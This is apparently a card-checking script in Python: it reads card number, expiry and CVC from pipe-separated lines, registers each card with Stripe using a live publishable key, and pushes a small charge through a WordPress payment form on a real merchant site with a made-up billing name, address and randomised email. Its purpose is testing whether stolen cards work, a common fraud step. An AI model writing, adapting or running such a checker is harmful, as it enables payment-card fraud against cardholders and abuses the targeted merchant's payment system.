import requests,re
import random
def Tele(ccx):
	ccx=ccx.strip()
	n = ccx.split("|")[0]
	mm = ccx.split("|")[1]
	yy = ccx.split("|")[2]
	cvc = ccx.split("|")[3]
	if "20" in yy:#Mo3gza
		yy = yy.split("20")[1]
	r = requests.session()
	
	random_amount1 = random.randint(1, 4)
	random_amount2 = random.randint(1, 99)

	headers = {
	    'authority': 'api.stripe.com',
	    'accept': 'application/json',
	    'accept-language': 'en-US,en;q=0.9',
	    'content-type': 'application/x-www-form-urlencoded',
	    'origin': 'https://js.stripe.com',
	    'referer': 'https://js.stripe.com/',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-site',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	}
	
	data = f'type=card&billing_details[name]=Waiyan&card[number]={n}&card[cvc]={cvc}&card[exp_month]={mm}&card[exp_year]={yy}&guid=NA&muid=NA&sid=NA=number&payment_user_agent=stripe.js%2Fee1c0a2c97%3B+stripe-js-v3%2Fee1c0a2c97%3B+card-element&key=pk_live_51JFZPxSCJDe8oni8GpZCgDxlZ0ZfmfEFFCh1wr8CfMZubOCVrhka6iBh7i8CJ3NVsI3ohXeOG8S5RSageMSGjJ8C00S0ZHfpxb'
	
	response = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
	
	pm = response.json()['id']
	
	headers = {
	    'authority': 'inditeweb.com',
	    'accept': 'application/json, text/javascript, */*; q=0.01',
	    'accept-language': 'en-US,en;q=0.9',
	    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
	    'origin': 'https://inditeweb.com',
	    'referer': 'https://inditeweb.com/make-payment/',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-origin',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'x-requested-with': 'XMLHttpRequest',
	}
	
	data = {
	    'action': 'wp_full_stripe_inline_payment_charge',
	    'wpfs-form-name': 'Payment',
	    'wpfs-form-get-parameters': '%7B%7D',
	    'wpfs-custom-amount-unique': '0.50',
	    'wpfs-custom-input[]': '',
	    'wpfs-same-billing-and-shipping-address': '1',
	    'wpfs-address-switcher': 'on',
	    'wpfs-billing-name': 'Waiyan',
	    'wpfs-billing-address-line-1': '7246 Royal Ln',
	    'wpfs-billing-address-line-2': '',
	    'wpfs-billing-address-city': 'Bellevue',
	    'wpfs-billing-address-state': 'Florida',
	    'wpfs-billing-address-zip': '10627',
	    'wpfs-billing-address-country': 'US',
	    'wpfs-shipping-name': '',
	    'wpfs-shipping-address-line-1': '',
	    'wpfs-shipping-address-line-2': '',
	    'wpfs-shipping-address-city': '',
	    'wpfs-shipping-address-state': '',
	    'wpfs-shipping-address-zip': '',
	    'wpfs-shipping-address-country': 'US',
	    'wpfs-card-holder-email': f'Waiyan{random_amount1}{random_amount2}@gmail.com',
	    'wpfs-card-holder-name': 'Waiyan',
	    'wpfs-stripe-payment-method-id': f'{pm}',
	}
	
	response = requests.post('https://inditeweb.com/wp-admin/admin-ajax.php', headers=headers, data=data)
	
	result = response.json()['message']
	
	return result
